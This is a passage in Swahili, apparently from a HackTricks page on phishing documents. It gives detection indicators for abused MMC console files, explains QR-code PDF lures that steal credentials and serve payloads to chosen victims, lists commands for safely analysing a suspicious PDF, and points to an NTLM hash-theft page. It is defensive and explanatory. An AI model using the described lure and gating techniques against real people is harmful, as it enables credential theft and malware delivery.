Viashiria muhimu vya uchunguzi wakati wa utekelezaji ni `mmc.exe` kupakia CLR au vipengele vya hati, kuanzisha miunganisho ya mtandao, au kuanzisha `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe`, au faili inayotekelezeka isiyotarajiwa. Muundo huu ni halali, kwa hivyo ugunduzi unapaswa kuoanisha **chanzo + maudhui ya XML/hati yenye shaka + tabia ya `mmc.exe`** badala ya kuzuia kila MSC.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>PDF/QR zinazoelekeza upya na udhibiti wa uwasilishaji wa payload

PDF haihitaji kuwa na udhaifu wa kiusalama ili iwe na manufaa. Kampeni za hivi majuzi huweka **msimbo wa QR au kiungo cha kawaida** kwenye hati inayoonekana kuwa salama, huhamisha kipindi cha kivinjari kutoka kwenye udhibiti wa barua pepe, na kubinafsisha anwani lengwa kwa kutumia anwani ya mpokeaji. Microsoft iliripoti PDF za mwaka 2025 ambazo URL za QR zilikuwa za kipekee kwa kila mpokeaji na kuelekeza kwenye miundombinu ya RaccoonO365 ya kuiba vitambulisho; msururu sambamba ulitumia udhibiti kulingana na IP/mazingira ili kuwasilisha mfuatano wa JavaScript/MSI kwa wageni waliochaguliwa, lakini PDF isiyo na madhara kwa vichanganuzi au wateja wasiokubalika.<sup>[[10]](#references)</sup>

Chunguza vitendo vyote vya PDF pamoja na misimbo ya QR inayoonyeshwa. QR inaweza kuchorwa kwa vekta badala ya kuhifadhiwa kama picha inayoweza kutolewa, kwa hiyo badilisha kila ukurasa kuwa picha na pia utoe picha zilizopachikwa:

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

Kagua anwani lengwa zilizofasuliwa na uelekezaji upya kutoka kwenye mfumo wa uchanganuzi uliotengwa bila kuingia kwenye akaunti. Vipengele muhimu vya kutafuta ni pamoja na PDF zenye QR pekee na sehemu tupu karibu zote za ujumbe wa barua pepe, anwani ya barua pepe ya mpokeaji iliyopachikwa kwenye kigezo cha hoja, uelekezaji upya kadhaa kupitia huduma za upangishaji zinazoaminika, na maudhui tofauti kulingana na IP, eneo la kijiografia, vidakuzi, kiashiria cha chanzo, au wakala wa mtumiaji. Linganisha maombi kwa kutumia wasifu zilizodhibitiwa kwa kuwa uchukuaji mmoja tu wa sandbox unaweza kupokea chambo.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>Faili za Windows za kuiba heshi za NTLM

Angalia ukurasa kuhusu **maeneo ya kuiba vitambulisho vya NTLM**:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [HTB Job – Makro ya LibreOffice → webshell ya IIS → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – Kampeni ya ZipLine: Shambulio tata la hadaa linalolenga kampuni za Marekani](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – Programu hasidi kwa Mtindo: Kufuatilia mbinu za Dropping Elephant kupitia msururu wa vipakiaji wenye mandhari ya China](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [Tekeleza utekaji wa TypeLib – Mbinu mpya ya kudumu ya COM (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – Kipakiaji cha PhantomVAI husambaza aina mbalimbali za programu za kuiba taarifa](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – Steganografia (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – Kuficha maudhui ya mchakato (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – Utekelezaji kupitia programu za msanidi zinazoaminika: MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource: Microsoft Management Console kwa ufikiaji wa awali na kukwepa ugunduzi](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Blogu ya Usalama ya Microsoft – Watendaji tishio hutumia msimu wa kodi kuendesha kampeni za hadaa zenye mada ya kodi](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – Mlolongo wa uwasilishaji wa UAT-11587 na mlango wa nyuma wa Antino](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs - BITTER Yapanua Silaha Zake kwa PapRAT](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn - amri ya ftp](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS - Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn - Aina ya Kitendo Maalum 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn - Chaguo za Usindikaji wa Urejeshaji wa Kitendo Maalum](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - Gorbag: Orcs kwenye mpaka (waraka mweupe)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [Utafiti wa ESET - Gorbag: Orcs kwenye mpaka wakikusanya taarifa za kijasusi kutoka Ukraine](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
